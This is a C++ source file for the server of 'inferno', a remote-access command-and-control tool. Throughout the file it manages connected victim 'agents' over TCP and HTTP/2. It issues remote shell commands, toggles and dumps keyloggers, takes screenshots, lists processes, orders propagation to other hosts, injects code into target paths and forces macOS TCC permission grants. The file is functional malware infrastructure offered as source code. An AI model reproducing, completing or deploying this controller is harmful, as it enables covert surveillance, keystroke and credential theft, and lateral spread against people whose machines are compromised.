#include "../../include/network/server.hpp"
#include "../../common/include/Opcodes.hpp"
#include "../../common/include/CryptoContext.hpp"
#include <openssl/rand.h>
#include <iostream>
#include <algorithm>
#include <iomanip>
#ifdef _WIN32
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <winsock2.h>
#else
#include <arpa/inet.h>
#endif
#include "../../common/include/Packet.hpp"

namespace inferno {

Server::Server(uint16_t port, uint16_t http2_port, QObject* parent)
    : QObject(parent)
    , m_port(port)
    , m_running(false)
    , m_last_heartbeat(std::time(nullptr))
    , m_http2_port(http2_port)
{}

Server::~Server() { stop(); }

bool Server::start() {
    if (!m_listen_socket.bindNode("0.0.0.0", m_port)) {
        emit statusMessage(QString("Error: bindNode failed on port %1").arg(m_port));
        return false;
    }
    if (!m_listen_socket.listen()) {
        std::cerr << "[Server] listen() failed\n";
        return false;
    }
    m_port = m_listen_socket.getPort();
    m_running = true;
    emit statusMessage(QString("Inferno Server listening on port %1").arg(m_port));

#ifdef INFERNO_HAVE_NGHTTP2
    if (m_http2_port > 0) {
        auto cb = [this](int client_id, const uint8_t* data, size_t len) {
            onHttp2Data(client_id, data, len);
        };
        auto dc = [this](int client_id) { H2ClientDisconnected(client_id); };
        if (!m_http2.start(m_http2_port, cb, dc)) {
            std::cerr << "[Server] Failed to start HTTP/2 server on port " << m_http2_port << "\n";
        } else {
            emit statusMessage(QString("HTTP/2 Server listening on port %1").arg(m_http2_port));
        }
    }
#endif

    return true;
}

void Server::run() {
    if (!m_running) {
        std::cerr << "[Server] Call start() before run()\n";
        return;
    }

    while (m_running) {
        fd_set read_fds;
        FD_ZERO(&read_fds);
        FD_SET(m_listen_socket.getFd(), &read_fds);
        int max_fd = m_listen_socket.getFd();

        for (const auto& client : m_clients) {
            FD_SET(client.socket.getFd(), &read_fds);
            if (client.socket.getFd() > max_fd)
                max_fd = client.socket.getFd();
        }

#ifdef INFERNO_HAVE_NGHTTP2
        if (m_http2.isRunning()) {
            int h2_fd = m_http2.listenFd();
            if (h2_fd >= 0) {
                FD_SET(h2_fd, &read_fds);
                if (h2_fd > max_fd) max_fd = h2_fd;
            }
        }
#endif

        struct timeval timeout;
        timeout.tv_sec = 1;
        timeout.tv_usec = 0;

        int activity = ::select(max_fd + 1, &read_fds, nullptr, nullptr, &timeout);

        if (activity < 0) {
            std::cerr << "[Server] select() error\n";
            break;
        }

        time_t now = std::time(nullptr);
        if (now - m_last_heartbeat >= 5) {
            m_last_heartbeat = now;
            for (auto& client : m_clients) {
                client.socket.sendPacket(static_cast<uint16_t>(Opcode::PING), "");
            }
#ifdef INFERNO_HAVE_NGHTTP2
            // HTTP/2: server cannot initiate streams; PING is piggybacked
            // on responses to client-initiated streams.
#endif
        }

        if (FD_ISSET(m_listen_socket.getFd(), &read_fds)) {
            auto new_socket = m_listen_socket.acceptNode();
            if (new_socket.has_value()) {
                emit statusMessage(QString("New TCP Agent: %1").arg(QString::fromStdString(new_socket->getIp())));

                uint8_t greeting[CryptoContext::GREETING_SIZE];
                if (RAND_bytes(greeting, sizeof(greeting)) != 1) {
                    new_socket->close();
                    continue;
                }

                bool sent = new_socket->sendRaw(greeting, sizeof(greeting));
                if (!sent) { new_socket->close(); continue; }

                auto key = CryptoContext::deriveSessionKey(greeting);
                if (key.size() != CryptoContext::SESSION_KEY_SIZE) { new_socket->close(); continue; }
                new_socket->setSessionKey(key.data(), key.size());
                new_socket->sendPacket(static_cast<uint16_t>(Opcode::SYS_REQ_INFO), "");

                m_clients.push_back({std::move(*new_socket), {}});
            }
        }

        std::vector<int> to_remove;
        for (auto& client : m_clients) {
            if (FD_ISSET(client.socket.getFd(), &read_fds)) {
                std::vector<uint8_t> raw_chunk;
                ssize_t bytes = client.socket.receiveData(raw_chunk, 4096);
                if (bytes <= 0) {
                    emit agentDisconnected(QString::fromStdString(client.socket.getIp()));
                    to_remove.push_back(client.socket.getFd());
                } else {
                    client.buffer.insert(client.buffer.end(), raw_chunk.begin(), raw_chunk.end());
                    processPacketBuffer(client);
                }
            }
        }

        m_clients.erase(
            std::remove_if(m_clients.begin(), m_clients.end(),
                [&to_remove](const ClientContext& ctx) {
                    return std::find(to_remove.begin(), to_remove.end(), ctx.socket.getFd())
                           != to_remove.end();
                }),
            m_clients.end()
        );

#ifdef INFERNO_HAVE_NGHTTP2
        m_http2.poll();
#endif
    }
}

void Server::stop() {
    m_running = false;
#ifdef INFERNO_HAVE_NGHTTP2
    m_http2.stop();
    m_http2_clients.clear();
#endif
    m_clients.clear();
}

bool Server::isRunning() const { return m_running; }
uint16_t Server::getPort() const { return m_port; }

// ── TCP packet processing ──────────────────────────────────────────────

void Server::processPacketBuffer(ClientContext& client) {
    while (true) {
        auto packet_opt = client.socket.receivePacket(client.buffer);
        if (!packet_opt.has_value()) break;

        uint16_t opcode = packet_opt->getOpcode();
        const auto& payload = packet_opt->getPayload();
        std::string payload_str(payload.begin(), payload.end());

        if (opcode == static_cast<uint16_t>(Opcode::SYS_RES_INFO)) {
            emit agentConnected(QString::fromStdString(client.socket.getIp()),
                                QString::fromStdString(payload_str));
            client.socket.sendPacket(static_cast<uint16_t>(Opcode::PROC_LIST_REQ), "");
        } else if (opcode == static_cast<uint16_t>(Opcode::CMD_RES)) {
            QString output = QString::fromStdString(
                sanitizeOutput(payload_str, 3, payload_str.size() - 3));
            if (output.isEmpty()) output = "[COMMAND COMPLETED WITH NO OUTPUT]";
            emit shellOutputReceived(QString::fromStdString(client.socket.getIp()), output);
        } else if (opcode == static_cast<uint16_t>(Opcode::PROC_LIST_RES)) {
            if (payload.size() >= 5) {
                uint16_t count = (static_cast<uint16_t>(payload[3]) << 8) | payload[4];
                QString output = "\n--- REMOTE PROCESS LIST ---\nPID\tNAME\n";
                size_t offset = 5;
                for (uint16_t i = 0; i < count && offset + 6 <= payload.size(); ++i) {
                    uint32_t pid =
                        (static_cast<uint32_t>(payload[offset]) << 24) |
                        (static_cast<uint32_t>(payload[offset+1]) << 16) |
                        (static_cast<uint32_t>(payload[offset+2]) << 8) |
                        static_cast<uint32_t>(payload[offset+3]);
                    uint16_t nlen = (static_cast<uint16_t>(payload[offset+4]) << 8) | payload[offset+5];
                    offset += 6;
                    if (offset + nlen <= payload.size()) {
                        std::string name(reinterpret_cast<const char*>(&payload[offset]), nlen);
                        output += QString("%1\t%2\n").arg(pid).arg(QString::fromStdString(name));
                        offset += nlen;
                    }
                }
                emit processListReceived(QString::fromStdString(client.socket.getIp()), output);
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::PONG)) {
            if (!payload.empty()) {
                emit keylogReceived(QString::fromStdString(client.socket.getIp()),
                    QString::fromStdString(sanitizeOutput(payload_str, 0, payload_str.size())));
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::KEYLOG_DATA)) {
            emit keylogReceived(QString::fromStdString(client.socket.getIp()),
                QString::fromStdString(sanitizeOutput(payload_str, 12, payload_str.size() - 12)));
        } else if (opcode == static_cast<uint16_t>(Opcode::PROPAGATE_RES)) {
            if (payload.size() >= 3) {
                bool success = payload[0] != 0;
                uint16_t out_len = (static_cast<uint16_t>(payload[1]) << 8) | payload[2];
                std::string output = (3 + static_cast<size_t>(out_len) <= payload.size())
                    ? sanitizeOutput(payload_str, 3, out_len) : std::string();
                emit propagationResultReceived(QString::fromStdString(client.socket.getIp()),
                    QString("%1 | %2").arg(success ? "SUCCESS" : "FAILED").arg(QString::fromStdString(output)));
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::SCAN_RESULT)) {
            emit scanResultReceived(QString::fromStdString(client.socket.getIp()),
                QString::fromStdString(payload_str));
        } else if (opcode == static_cast<uint16_t>(Opcode::INJECT_RES)) {
            bool success = !payload_str.empty() && payload_str.back() == '1';
            QStringList parts = QString::fromStdString(payload_str).split('|');
            QString path = parts.size() >= 1 ? parts[0] : QString();
            emit injectResultReceived(QString::fromStdString(client.socket.getIp()), success, path);
        } else if (opcode == static_cast<uint16_t>(Opcode::TCC_GRANT_RES)) {
            bool success = !payload_str.empty() && payload_str.back() == '1';
            QStringList parts = QString::fromStdString(payload_str).split('|');
            QString bundleId = parts.size() >= 1 ? parts[0] : QString();
            emit tccGrantResultReceived(QString::fromStdString(client.socket.getIp()), bundleId, success);
        } else if (opcode == static_cast<uint16_t>(Opcode::SCREENSHOT_RES)) {
            bool ok = payload.size() >= 14;
            uint16_t status = 1;
            int w = 0, h = 0;
            QByteArray jpeg;
            if (ok) {
                status = (static_cast<uint16_t>(payload[0]) << 8) | payload[1];
                w = static_cast<int>((static_cast<uint32_t>(payload[2]) << 24) |
                    (static_cast<uint32_t>(payload[3]) << 16) |
                    (static_cast<uint32_t>(payload[4]) << 8) |
                    static_cast<uint32_t>(payload[5]));
                h = static_cast<int>((static_cast<uint32_t>(payload[6]) << 24) |
                    (static_cast<uint32_t>(payload[7]) << 16) |
                    (static_cast<uint32_t>(payload[8]) << 8) |
                    static_cast<uint32_t>(payload[9]));
                uint32_t sz = (static_cast<uint32_t>(payload[10]) << 24) |
                    (static_cast<uint32_t>(payload[11]) << 16) |
                    (static_cast<uint32_t>(payload[12]) << 8) |
                    static_cast<uint32_t>(payload[13]);
                if (14 + sz <= payload.size() && sz > 0) {
                    jpeg = QByteArray(reinterpret_cast<const char*>(&payload[14]),
                                      static_cast<int>(sz));
                }
            }
            emit screenshotReceived(QString::fromStdString(client.socket.getIp()), jpeg, w, h, status == 0);
        }

        size_t packet_size = sizeof(PacketHeader) + packet_opt->getWirePayloadSize();
        client.buffer.erase(client.buffer.begin(), client.buffer.begin() + packet_size);
    }
}

// ── HTTP/2 integration ─────────────────────────────────────────────────

#ifdef INFERNO_HAVE_NGHTTP2

void Server::onHttp2Data(int client_id, const uint8_t* data, size_t len) {
    auto* ctx = findHttp2Client(client_id);
    if (!ctx) return;

    if (!ctx->greeting_sent) {
        uint8_t greeting[CryptoContext::GREETING_SIZE];
        if (RAND_bytes(greeting, sizeof(greeting)) != 1) {
            std::fprintf(stderr, "[Server] Greeting generation failed for h2 client %d\n", client_id);
            return;
        }

        auto key = CryptoContext::deriveSessionKey(greeting);
        if (key.size() != Packet::SESSION_KEY_SIZE) {
            std::fprintf(stderr, "[Server] Greeting key derivation failed for h2 client %d\n", client_id);
            return;
        }
        std::memcpy(ctx->session_key, key.data(), Packet::SESSION_KEY_SIZE);
        ctx->malleable = true;
        ctx->send_counter = 0;
        ctx->recv_counter = 0;
        ctx->greeting_sent = true;

        std::fprintf(stderr, "[Server] Greeting sent to client %d key[0]=0x%02x\n",
                     client_id, key.data()[0]);
        m_http2.sendResponse(client_id, greeting, sizeof(greeting));
        return;
    }

    std::fprintf(stderr, "[Server] onHttp2Data client=%d len=%zu greeting_sent=%d buf=%zu\n",
                 client_id, len, ctx->greeting_sent, ctx->buffer.size());
    ctx->buffer.insert(ctx->buffer.end(), data, data + len);
    processHttp2Packet(*ctx);
}

void Server::processHttp2Packet(Http2ClientContext& client) {
    while (true) {
        std::optional<Packet> packet_opt;
        if (client.malleable) {
            std::fprintf(stderr, "[Server] processHttp2Packet: trying malleable deserialize, buf=%zu counter=%llu\n",
                         client.buffer.size(), static_cast<unsigned long long>(client.recv_counter));
            packet_opt = Packet::deserialize(client.buffer, client.session_key, client.recv_counter);
            if (packet_opt.has_value()) {
                ++client.recv_counter;
                std::fprintf(stderr, "[Server] processHttp2Packet: deserialized opcode=%d\n",
                             static_cast<int>(packet_opt->getOpcode()));
            } else {
                std::fprintf(stderr, "[Server] processHttp2Packet: deserialize failed\n");
            }
        } else {
            packet_opt = Packet::deserialize(client.buffer, nullptr, 0);
        }
        if (!packet_opt.has_value()) break;

        uint16_t opcode = packet_opt->getOpcode();
        const auto& payload = packet_opt->getPayload();
    std::string payload_str(payload.begin(), payload.end());

    QString client_label = QString("h2-%1").arg(client.http2_id);

        if (opcode == static_cast<uint16_t>(Opcode::SYS_RES_INFO)) {
            emit agentConnected(client_label, QString::fromStdString(payload_str));
            sendToHttp2Client(client.http2_id, static_cast<uint16_t>(Opcode::PROC_LIST_REQ), "");
        } else if (opcode == static_cast<uint16_t>(Opcode::CMD_RES)) {
            QString output = QString::fromStdString(
                sanitizeOutput(payload_str, 3, payload_str.size() - 3));
            if (output.isEmpty()) output = "[COMMAND COMPLETED WITH NO OUTPUT]";
            emit shellOutputReceived(client_label, output);
        } else if (opcode == static_cast<uint16_t>(Opcode::PROC_LIST_RES)) {
            if (payload.size() >= 5) {
                uint16_t count = (static_cast<uint16_t>(payload[3]) << 8) | payload[4];
                QString output = "\n--- REMOTE PROCESS LIST ---\nPID\tNAME\n";
                size_t offset = 5;
                for (uint16_t i = 0; i < count && offset + 6 <= payload.size(); ++i) {
                    uint32_t pid =
                        (static_cast<uint32_t>(payload[offset]) << 24) |
                        (static_cast<uint32_t>(payload[offset+1]) << 16) |
                        (static_cast<uint32_t>(payload[offset+2]) << 8) |
                        static_cast<uint32_t>(payload[offset+3]);
                    uint16_t nlen = (static_cast<uint16_t>(payload[offset+4]) << 8) | payload[offset+5];
                    offset += 6;
                    if (offset + nlen <= payload.size()) {
                        output += QString("%1\t%2\n").arg(pid).arg(QString::fromStdString(
                            sanitizeOutput(
                                std::string(reinterpret_cast<const char*>(&payload[offset]), nlen),
                                0, nlen)));
                        offset += nlen;
                    }
                }
                emit processListReceived(client_label, output);
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::PONG)) {
            if (!payload.empty()) {
                emit keylogReceived(client_label,
                    QString::fromStdString(sanitizeOutput(payload_str, 0, payload_str.size())));
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::KEYLOG_DATA)) {
            emit keylogReceived(client_label,
                QString::fromStdString(sanitizeOutput(payload_str, 12, payload_str.size() - 12)));
        } else if (opcode == static_cast<uint16_t>(Opcode::PROPAGATE_RES)) {
            if (payload.size() >= 3) {
                bool success = payload[0] != 0;
                uint16_t out_len = (static_cast<uint16_t>(payload[1]) << 8) | payload[2];
                std::string output = (3 + static_cast<size_t>(out_len) <= payload.size())
                    ? sanitizeOutput(payload_str, 3, out_len) : std::string();
                emit propagationResultReceived(client_label,
                    QString("%1 | %2").arg(success ? "SUCCESS" : "FAILED").arg(QString::fromStdString(output)));
            }
        } else if (opcode == static_cast<uint16_t>(Opcode::SCAN_RESULT)) {
            emit scanResultReceived(client_label, QString::fromStdString(payload_str));
        } else if (opcode == static_cast<uint16_t>(Opcode::INJECT_RES)) {
            bool success = !payload_str.empty() && payload_str.back() == '1';
            QStringList parts = QString::fromStdString(payload_str).split('|');
            emit injectResultReceived(client_label, success, parts.size() >= 1 ? parts[0] : QString());
        } else if (opcode == static_cast<uint16_t>(Opcode::TCC_GRANT_RES)) {
            bool success = !payload_str.empty() && payload_str.back() == '1';
            QStringList parts = QString::fromStdString(payload_str).split('|');
            emit tccGrantResultReceived(client_label,
                parts.size() >= 1 ? parts[0] : QString(), success);
        } else if (opcode == static_cast<uint16_t>(Opcode::SCREENSHOT_RES)) {
            bool ok = payload.size() >= 14;
            uint16_t status = 1;
            int w = 0, h = 0;
            QByteArray jpeg;
            if (ok) {
                status = (static_cast<uint16_t>(payload[0]) << 8) | payload[1];
                w = static_cast<int>((static_cast<uint32_t>(payload[2]) << 24) |
                    (static_cast<uint32_t>(payload[3]) << 16) |
                    (static_cast<uint32_t>(payload[4]) << 8) |
                    static_cast<uint32_t>(payload[5]));
                h = static_cast<int>((static_cast<uint32_t>(payload[6]) << 24) |
                    (static_cast<uint32_t>(payload[7]) << 16) |
                    (static_cast<uint32_t>(payload[8]) << 8) |
                    static_cast<uint32_t>(payload[9]));
                uint32_t sz = (static_cast<uint32_t>(payload[10]) << 24) |
                    (static_cast<uint32_t>(payload[11]) << 16) |
                    (static_cast<uint32_t>(payload[12]) << 8) |
                    static_cast<uint32_t>(payload[13]);
                if (14 + sz <= payload.size() && sz > 0) {
                    jpeg = QByteArray(reinterpret_cast<const char*>(&payload[14]),
                                      static_cast<int>(sz));
                }
            }
            emit screenshotReceived(client_label, jpeg, w, h, status == 0);
        }

        size_t packet_size = sizeof(PacketHeader) + packet_opt->getWirePayloadSize();
        client.buffer.erase(client.buffer.begin(), client.buffer.begin() + packet_size);
    }

    flushPendingH2Commands(client.http2_id);
}

Server::Http2ClientContext* Server::findHttp2Client(int http2_id) {
    for (auto& c : m_http2_clients) {
        if (c.http2_id == http2_id) return &c;
    }
    Http2ClientContext ctx;
    std::memset(&ctx, 0, sizeof(ctx));
    ctx.http2_id = http2_id;
    m_http2_clients.push_back(ctx);
    return &m_http2_clients.back();
}

void Server::H2ClientDisconnected(int client_id) {
    for (auto it = m_http2_clients.begin(); it != m_http2_clients.end(); ++it) {
        if (it->http2_id == client_id) {
            m_http2_clients.erase(it);
            return;
        }
    }
}

int Server::sendToHttp2Client(int http2_id, uint16_t opcode, const std::string& payload) {
    auto* ctx = findHttp2Client(http2_id);
    if (!ctx) return -1;

    std::vector<uint8_t> data;
    if (ctx->malleable) {
        Packet p(opcode, payload, ctx->session_key, ctx->send_counter);
        data = p.serialize();
        ++ctx->send_counter;
    } else {
        Packet p(opcode, payload);
        data = p.serialize();
    }
    if (data.empty()) return -1;

    return m_http2.sendResponse(http2_id, data.data(), data.size());
}

void Server::enqueueH2Command(int http2_id, uint16_t opcode, const std::string& payload) {
    std::lock_guard<std::mutex> lock(m_h2_mutex);
    auto* ctx = findHttp2Client(http2_id);
    if (ctx) {
        ctx->pending_commands.push_back({opcode, payload});
    }
}

void Server::flushPendingH2Commands(int http2_id) {
    std::lock_guard<std::mutex> lock(m_h2_mutex);
    auto* ctx = findHttp2Client(http2_id);
    if (!ctx || ctx->pending_commands.empty()) return;

    while (!ctx->pending_commands.empty()) {
        auto [opcode, payload] = ctx->pending_commands.front();
        ctx->pending_commands.pop_front();
        sendToHttp2Client(http2_id, opcode, payload);
    }
}

#else

void Server::onHttp2Data(int, const uint8_t*, size_t) {}
void Server::processHttp2Packet(Http2ClientContext&) {}
Server::Http2ClientContext* Server::findHttp2Client(int) { return nullptr; }
int Server::sendToHttp2Client(int, uint16_t, const std::string&) { return -1; }
void Server::enqueueH2Command(int, uint16_t, const std::string&) {}
void Server::flushPendingH2Commands(int) {}
void Server::H2ClientDisconnected(int) {}

#endif

// ── Command dispatch ───────────────────────────────────────────────────

static bool sendToTcpClient(std::vector<Server::ClientContext>& clients,
                             const QString& ip, uint16_t opcode,
                             const std::string& payload) {
    for (auto& client : clients) {
        if (QString::fromStdString(client.socket.getIp()) == ip) {
            if (client.socket.sendPacket(opcode, payload)) {
                return true;
            }
        }
    }
    return false;
}

#ifdef INFERNO_HAVE_NGHTTP2
static std::mutex g_h2_cmd_mutex;

static bool sendToH2Client(std::list<Server::Http2ClientContext>& h2_clients,
                            const QString& ip,
                            uint16_t opcode, const std::string& payload) {
    QString prefix = "h2-";
    if (!ip.startsWith(prefix)) return false;
    int h2_id = QStringView(ip).mid(prefix.size()).toInt();
    std::lock_guard<std::mutex> lock(g_h2_cmd_mutex);
    for (auto& c : h2_clients) {
        if (c.http2_id == h2_id) {
            c.pending_commands.push_back({opcode, payload});
            return true;
        }
    }
    return false;
}
#endif

void Server::sendShellCommand(const QString& ip, const QString& cmd) {
    std::string cmd_str = cmd.toStdString();
    std::string payload;
    uint16_t len = static_cast<uint16_t>(cmd_str.size());
    payload.push_back(static_cast<char>((len >> 8) & 0xFF));
    payload.push_back(static_cast<char>(len & 0xFF));
    payload.append(cmd_str);
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::CMD_EXEC), payload)) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::CMD_EXEC), payload);
#endif
    }
}

void Server::sendPropagationCommand(const QString& ip, uint8_t cmd, const QString& target) {
    std::string payload;
    payload.push_back(static_cast<char>(cmd));
    payload.append(target.toStdString());
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::PROPAGATE), payload)) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::PROPAGATE), payload);
#endif
    }
}

void Server::sendInjectCommand(const QString& ip, const QString& targetPath) {
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::INJECT), targetPath.toStdString())) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::INJECT), targetPath.toStdString());
#endif
    }
}

void Server::sendScreenshotCommand(const QString& ip, uint8_t subtype) {
    std::string payload(1, static_cast<char>(subtype));
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::SCREENSHOT_REQ), payload)) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::SCREENSHOT_REQ), payload);
#endif
    }
}

void Server::sendTccGrantCommand(const QString& ip, const QString& bundleId) {
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::TCC_GRANT), bundleId.toStdString())) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::TCC_GRANT), bundleId.toStdString());
#endif
    }
}

void Server::requestProcessList(const QString& ip) {
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::PROC_LIST_REQ), "")) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::PROC_LIST_REQ), "");
#endif
    }
}

void Server::toggleKeylogger(const QString& ip, bool active) {
    Opcode op = active ? Opcode::KEYLOG_START : Opcode::KEYLOG_STOP;
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(op), "")) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(op), "");
#endif
    }
}

void Server::requestKeylogDump(const QString& ip) {
    if (!sendToTcpClient(m_clients, ip, static_cast<uint16_t>(Opcode::KEYLOG_DUMP), "")) {
#ifdef INFERNO_HAVE_NGHTTP2
        sendToH2Client(m_http2_clients, ip, static_cast<uint16_t>(Opcode::KEYLOG_DUMP), "");
#endif
    }
}

void Server::disconnectAgent(const QString& ip) {
    for (auto it = m_clients.begin(); it != m_clients.end(); ++it) {
        if (QString::fromStdString(it->socket.getIp()) == ip) {
            if (it->socket.isValid()) {
#ifdef _WIN32
                ::shutdown(it->socket.getFd(), SD_BOTH);
#else
                ::shutdown(it->socket.getFd(), SHUT_RDWR);
#endif
                it->socket.close();
            }
            m_clients.erase(it);
            return;
        }
    }
#ifdef INFERNO_HAVE_NGHTTP2
    QString prefix = "h2-";
    if (ip.startsWith(prefix)) {
        int h2_id = QStringView(ip).mid(prefix.size()).toInt();
        for (auto it = m_http2_clients.begin(); it != m_http2_clients.end(); ++it) {
            if (it->http2_id == h2_id) {
                m_http2_clients.erase(it);
                return;
            }
        }
    }
#endif
}

std::string Server::sanitizeOutput(const std::string& s, size_t offset, size_t len) {
    std::string out;
    out.reserve(len);
    for (size_t i = offset; i < offset + len && i < s.size(); ++i) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c == '\n' || c == '\r' || c == '\t' || (c >= 0x20 && c != 0x7F)) {
            out.push_back(static_cast<char>(c));
        }
    }
    return out;
}

} // namespace inferno
